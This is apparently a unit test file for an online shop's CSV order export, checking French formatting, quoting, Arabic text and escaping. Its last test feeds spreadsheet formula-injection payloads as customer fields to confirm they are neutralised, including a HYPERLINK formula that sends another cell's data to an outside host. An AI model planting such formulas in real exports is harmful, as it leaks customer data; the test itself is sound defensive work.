import { ordersCsv, type CsvOrder } from './orders-csv.js';

const row: CsvOrder = {
  number: 1001,
  createdAt: new Date('2026-12-13T13:05:00.000Z'),
  status: 'toConfirm',
  firstName: 'Ali',
  lastName: 'Ben Salah',
  phone: '22345678',
  email: 'ali@exemple.tn',
  address: '12 rue de Marseille',
  city: 'Tunis',
  governorate: 'tunis',
  postalCode: '1000',
  lines: [
    { name: 'Hoodie Nuit', colourNameFr: 'Noir', size: 'm', quantity: 1 },
    { name: 'Hoodie Sable', colourNameFr: 'Camel', size: 'l', quantity: 2 },
  ],
  subtotalMillimes: 184_500,
  deliveryMillimes: 8_000,
  totalMillimes: 192_500,
  deliveryCompany: 'Intigo',
  trackingNumber: 'AB12',
};

describe('the orders export', () => {
  it('marks the file as UTF-8 and names its columns', () => {
    const csv = ordersCsv([]);
    expect(csv.startsWith('﻿')).toBe(true);
    expect(csv).toBe(
      '﻿Commande;Date;Statut;Client;Téléphone;E-mail;Adresse;Ville;Gouvernorat;Code postal;Articles;Sous-total;Livraison;Total;Paiement;Transporteur;Numéro de suivi\r\n',
    );
  });

  it('writes one order per row, in Tunis time, with French amounts', () => {
    const [, line] = ordersCsv([row]).split('\r\n');
    expect(line).toBe(
      'TV-1001;13/12/2026 14:05;À confirmer;Ali Ben Salah;22 345 678;ali@exemple.tn;12 rue de Marseille;Tunis;Tunis;1000;Hoodie Nuit (Noir, M) × 1 + Hoodie Sable (Camel, L) × 2;184,500;8,000;192,500;Paiement à la livraison;Intigo;AB12',
    );
  });

  it('quotes a value with a semicolon, a quote or a line break, and keeps accents and Arabic', () => {
    const odd = { ...row, firstName: 'Ali "Bob"', address: 'نهج ابن خلدون; 2e étage\nporte B', postalCode: null, deliveryCompany: null, trackingNumber: null };
    const [, line] = ordersCsv([odd]).split(/\r\n(?=TV-|$)/);
    expect(line).toContain('"Ali ""Bob"" Ben Salah"');
    expect(line).toContain('"نهج ابن خلدون; 2e étage\nporte B"');
    expect(line).toContain(';Tunis;;Hoodie');
    expect(line!.endsWith('Paiement à la livraison;;')).toBe(true);
  });

  it("never lets a customer's text run as a formula in Excel", () => {
    const sly = { ...row, firstName: '=HYPERLINK("http://x.tn?"&F3)', lastName: 'X', email: '-2+3@x.tn', address: '+216 rue', city: '@SUM(1)', trackingNumber: '\t=1+1' };
    const [, line] = ordersCsv([sly]).split(/\r\n(?=TV-|$)/);
    const cells = line!.split(';');
    expect(cells[3]).toBe(`"'=HYPERLINK(""http://x.tn?""&F3) X"`);
    expect(cells[5]).toBe("'-2+3@x.tn");
    expect(cells[6]).toBe("'+216 rue");
    expect(cells[7]).toBe("'@SUM(1)");
    expect(cells[16]).toBe("'\t=1+1");
    // The amounts stay numbers
    expect(cells.slice(11, 14)).toEqual(['184,500', '8,000', '192,500']);
  });
});
